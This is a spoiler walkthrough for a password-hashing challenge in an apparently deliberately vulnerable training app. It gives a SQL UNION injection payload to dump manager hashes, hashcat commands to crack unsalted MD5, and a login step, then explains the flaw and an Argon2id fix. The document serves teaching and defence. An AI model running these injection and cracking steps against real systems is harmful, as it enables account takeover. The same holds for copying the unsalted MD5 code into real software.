# Cracked shin pads (`weak-password-hashing`) — SPOILER

> [!WARNING]
> Spoiler: this is the full solution. Try the in-app hints first.

**Difficulty:** 3★ · **Category:** cryptographic-failures · **OWASP:** A04:2025 (Cryptographic Failures) · **CWE:** CWE-916 (Use of Password Hash With Insufficient Computational Effort), CWE-759 (Use of a One-Way Hash without a Salt)

## Goal

Turn the managers' dumped password hashes back into real passwords, and log in as one of the other (non-admin) seed managers through the normal login form.

This is a chain: you need the hashes first, and they come from [`sqli-player-search`](sqli-player-search.md). The solve only counts once that challenge is solved, so do it first.

## Walkthrough

All requests use the API at `http://127.0.0.1:3000` (the full stack; use `:3001` for `npm run dev`).

1. **Dump the hashes.** Use the UNION injection from `sqli-player-search` and keep just the usernames and hashes:

   ```bash
   curl -s -G "http://127.0.0.1:3000/api/players" \
     --data-urlencode "q=zzzz%') UNION SELECT id, username, email, password_hash, 'FW', 'ZZ', NULL, NULL, 99, NULL, NULL, NULL, NULL, NULL FROM managers -- " \
     | jq -r '.items[] | "\(.display_name):\(.last_name)"' > hashes.txt
   ```

   Each line is `username:<32 hex characters>`.

2. **Recognise the algorithm.** Look at what you dumped:

   - Every hash is exactly **32 hexadecimal characters** (128 bits). That is the shape of MD5. (SHA-1 is 40, SHA-256 is 64; bcrypt looks like `$2b$12$…`, Argon2 like `$argon2id$v=19$…`.)
   - There is **no salt**: no `$` separators, no second field, nothing per user next to the hash.
   - If two managers picked the same password, they would have the **same hash**. Duplicates in a dump are a giveaway that nothing unique to each user goes into the hash.

   So each value is just `md5(password)`.

3. **Crack them offline.** MD5 is designed to be fast; a single consumer GPU tries billions of candidates per second, and without a salt one pass over a wordlist checks every hash at once. With `hashcat`, mode `0` is raw MD5:

   ```bash
   cut -d: -f2 hashes.txt > md5.txt
   hashcat -m 0 -a 0 md5.txt rockyou.txt      # any common-passwords wordlist
   hashcat -m 0 md5.txt --show                 # print hash:password pairs
   ```

   John the Ripper works too (`--format=raw-md5`). Or skip the tools: paste a hash into any public hash lookup site, which is just a giant precomputed table of `md5(word) → word`. Because there is no salt, those tables apply directly.

   Several seed managers use passwords from the **top-20 most common passwords** list, and those crack instantly. Others have long random passwords and won't fall to a wordlist; neither will the admin, whose password is generated randomly per install. You only need one.

4. **Log in as the cracked manager** through the ordinary login form, or with curl:

   ```bash
   curl -s http://127.0.0.1:3000/api/auth/login \
     -H 'Content-Type: application/json' \
     -d '{"username":"<cracked username>","password":"<cracked password>"}' | jq .manager
   ```

   A successful login as a non-admin seed manager, after `sqli-player-search` is solved, solves the challenge.

## Why it works

The vulnerability is in `apps/api/src/auth/password.ts`:

```ts
// VULN(weak-password-hashing): unsalted MD5. …
export function hashPassword(password: string): string {
  return createHash('md5').update(password, 'utf8').digest('hex');
}

export function verifyPassword(password: string, storedHash: string): boolean {
  return hashPassword(password) === storedHash;
}
```

Two mistakes, one on top of the other:

- **A fast hash (CWE-916).** MD5 (like SHA-1 and SHA-256) is a general-purpose hash built to be cheap. For passwords, cheap means an attacker can test candidates as fast as you can compute hashes. Password hashing needs to be deliberately slow and memory-hungry.
- **No salt (CWE-759).** With no random per-user value mixed in, the same password always gives the same hash for every user and every app using plain MD5. Precomputed tables and lookup sites work, duplicate passwords show up straight away, and one wordlist pass attacks every account at once.

Neither matters until the hashes leak, and that is the point: password storage is the defence for the day *something else* fails. Here the SQL injection is that failure, and the weak storage turns a data leak into account takeover.

Detection lives in the `POST /api/auth/login` handler (`apps/api/src/routes/auth.ts`, `detectCrackedLogin`). After a correct password, it checks that the account is a non-admin seed manager (by id and username, from `packages/seed/data/managers.json`) and that `sqli-player-search` is already solved. Self-registered accounts and the admin never solve it.

## How to fix it

Use a dedicated password-hashing function with a per-user random salt and a tunable work factor. **Argon2id** is the first choice; **bcrypt** is fine where Argon2 isn't available. Both store the salt and parameters inside the hash string.

```ts
import argon2 from 'argon2';

export function hashPassword(password: string): Promise<string> {
  // Random 16-byte salt and parameters are stored in the returned string.
  return argon2.hash(password, { type: argon2.argon2id, memoryCost: 19_456, timeCost: 2, parallelism: 1 });
}

export async function verifyPassword(password: string, stored: string): Promise<boolean> {
  return argon2.verify(stored, password); // constant-time comparison
}
```

Migrating existing users without forcing a reset: **rehash on next login**. When a user logs in and the stored value is still a legacy 32-hex MD5, verify it the old way, then immediately store an Argon2id hash of the plaintext you just checked, and mark the row as upgraded. After a reasonable period, expire the accounts that never came back (force a reset) and delete the remaining MD5 values. To protect the dormant accounts straight away, you can also wrap the old hashes now, `argon2id(md5(password))`, and verify that way until they log in.

General guidance:

- Never use MD5, SHA-1 or plain SHA-2 for passwords, even "with a salt". Salting fixes rainbow tables but not speed.
- **Check new passwords against a breached-password list** (for example the Have I Been Pwned Pwned Passwords k-anonymity range API, or a local copy) and reject common ones, as NIST SP 800-63B recommends. The seed managers here would never have been allowed their passwords.
- Raise the work factor over time as hardware gets faster, and rehash on login when the stored parameters are out of date.
- Fix the leak too: parameterise the SQL (see [`sqli-player-search`](sqli-player-search.md)) and keep `password_hash` out of anything that doesn't need it.

## References

- OWASP Top 10:2025 — A04 Cryptographic Failures: <https://owasp.org/Top10/2025/>
- CWE-916: Use of Password Hash With Insufficient Computational Effort: <https://cwe.mitre.org/data/definitions/916.html>
- CWE-759: Use of a One-Way Hash without a Salt: <https://cwe.mitre.org/data/definitions/759.html>
- OWASP Password Storage Cheat Sheet: <https://cheatsheetseries.owasp.org/cheatsheets/Password_Storage_Cheat_Sheet.html>
- NIST SP 800-63B, Digital Identity Guidelines (memorized secrets): <https://pages.nist.gov/800-63-3/sp800-63b.html>
- hashcat hash modes (mode 0 = MD5): <https://hashcat.net/wiki/doku.php?id=example_hashes>
